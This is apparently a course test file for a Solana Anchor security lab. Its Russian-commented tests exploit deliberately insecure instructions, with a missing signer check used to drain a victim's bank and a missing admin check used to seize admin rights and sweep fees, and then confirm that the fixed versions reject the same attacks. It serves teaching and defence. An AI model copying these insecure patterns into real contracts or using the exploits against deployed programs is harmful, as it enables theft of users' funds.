/**
 * Security & Exploit Lab (силлабус, неделя 12).
 * Каждая уязвимость: 1) эксплойт срабатывает на `_insecure`-инструкции, 2) та же атака
 * на исправленной инструкции отклоняется программой.
 */
import * as anchor from "@coral-xyz/anchor";
import { Program } from "@coral-xyz/anchor";
import { Keypair, LAMPORTS_PER_SOL, PublicKey, Transaction, sendAndConfirmTransaction } from "@solana/web3.js";
import BN from "bn.js";
import { expect } from "chai";
import type { SecurityLab } from "../target/types/security_lab";

describe("security-lab (силлабус, неделя 12)", () => {
  const provider = anchor.AnchorProvider.env();
  anchor.setProvider(provider);
  const program = anchor.workspace.securityLab as Program<SecurityLab>;
  const conn = provider.connection;
  const admin = (provider.wallet as anchor.Wallet).payer;

  const alice = Keypair.generate(); // жертва
  const mallory = Keypair.generate(); // атакующий
  const pda = (...s: Buffer[]) => PublicKey.findProgramAddressSync(s, program.programId)[0];
  const config = pda(Buffer.from("config"));
  const bankOf = (u: PublicKey) => pda(Buffer.from("bank"), u.toBuffer());
  const sol = async (a: PublicKey) => (await conn.getBalance(a)) / LAMPORTS_PER_SOL;

  /** Отправить транзакцию, где платит и подписывает ТОЛЬКО `signer` (атакующий). */
  async function sendAs(builder: { transaction(): Promise<Transaction> }, signer: Keypair) {
    const tx = await builder.transaction();
    tx.feePayer = signer.publicKey;
    return sendAndConfirmTransaction(conn, tx, [signer]);
  }

  before(async () => {
    for (const u of [alice, mallory]) {
      await conn.confirmTransaction(await conn.requestAirdrop(u.publicKey, 10 * LAMPORTS_PER_SOL));
    }
    await program.methods.initConfig().accountsPartial({ admin: admin.publicKey, config }).rpc();
    for (const u of [alice, mallory]) {
      await program.methods
        .openBank()
        .accountsPartial({ owner: u.publicKey, bank: bankOf(u.publicKey) })
        .signers([u])
        .rpc();
    }
    // Alice кладёт 5 SOL (1% = 0.05 SOL уходит в комиссии)
    await program.methods
      .deposit(new BN(5 * LAMPORTS_PER_SOL))
      .accountsPartial({ owner: alice.publicKey, bank: bankOf(alice.publicKey), config })
      .signers([alice])
      .rpc();
  });

  describe("Уязвимость 1: нет проверки подписи (Missing Signer Check)", () => {
    it("ЭКСПЛОЙТ: Mallory выводит 2 SOL из банка Alice без её подписи", async () => {
      const before = await sol(mallory.publicKey);
      await sendAs(
        program.methods.withdrawInsecure(new BN(2 * LAMPORTS_PER_SOL)).accountsPartial({
          bank: bankOf(alice.publicKey),
          authority: alice.publicKey, // чужой адрес, подписи Alice нет
          recipient: mallory.publicKey,
        }),
        mallory, // платит и подписывает только Mallory
      );
      const gained = (await sol(mallory.publicKey)) - before;
      expect(gained).to.be.greaterThan(1.99); // украдено ~2 SOL (минус комиссия сети)
    });

    it("ИСПРАВЛЕНИЕ: та же атака на `withdraw` отклоняется (ConstraintSeeds)", async () => {
      try {
        await program.methods
          .withdraw(new BN(1 * LAMPORTS_PER_SOL))
          .accountsPartial({ owner: mallory.publicKey, bank: bankOf(alice.publicKey) })
          .signers([mallory])
          .rpc();
        expect.fail("атака должна была быть отклонена");
      } catch (e: any) {
        expect(e.error?.errorCode?.code).to.be.oneOf(["ConstraintSeeds", "ConstraintHasOne"]);
      }
    });

    it("ИСПРАВЛЕНИЕ: без подписи владельца транзакцию нельзя даже подписать", async () => {
      try {
        await sendAs(
          program.methods
            .withdraw(new BN(1 * LAMPORTS_PER_SOL))
            .accountsPartial({ owner: alice.publicKey, bank: bankOf(alice.publicKey) }),
          mallory,
        );
        expect.fail("должно упасть");
      } catch (e: any) {
        expect(String(e)).to.match(/[Ss]ignature/);
      }
    });

    it("а сама Alice выводит свои SOL как обычно", async () => {
      const before = await sol(alice.publicKey);
      await program.methods
        .withdraw(new BN(1 * LAMPORTS_PER_SOL))
        .accountsPartial({ owner: alice.publicKey, bank: bankOf(alice.publicKey) })
        .signers([alice])
        .rpc();
      expect((await sol(alice.publicKey)) - before).to.be.greaterThan(0.99);
    });
  });

  describe("Уязвимость 2: нет проверки прав админа (Missing has_one)", () => {
    it("ИСПРАВЛЕНИЕ: `set_admin` не даёт Mallory стать админом (NotAdmin)", async () => {
      try {
        await program.methods
          .setAdmin(mallory.publicKey)
          .accountsPartial({ admin: mallory.publicKey, config })
          .signers([mallory])
          .rpc();
        expect.fail("должно упасть");
      } catch (e: any) {
        expect(e.error?.errorCode?.code).to.eq("NotAdmin");
      }
    });

    it("ЭКСПЛОЙТ: Mallory назначает себя админом и забирает все комиссии", async () => {
      await program.methods
        .setAdminInsecure(mallory.publicKey)
        .accountsPartial({ caller: mallory.publicKey, config })
        .signers([mallory])
        .rpc();
      expect((await program.account.config.fetch(config)).admin.toBase58()).to.eq(mallory.publicKey.toBase58());

      const before = await sol(mallory.publicKey);
      await program.methods.sweepFees().accountsPartial({ admin: mallory.publicKey, config }).signers([mallory]).rpc();
      const stolen = (await sol(mallory.publicKey)) - before;
      expect(stolen).to.be.greaterThan(0.049); // 1% от 5 SOL
    });
  });
});
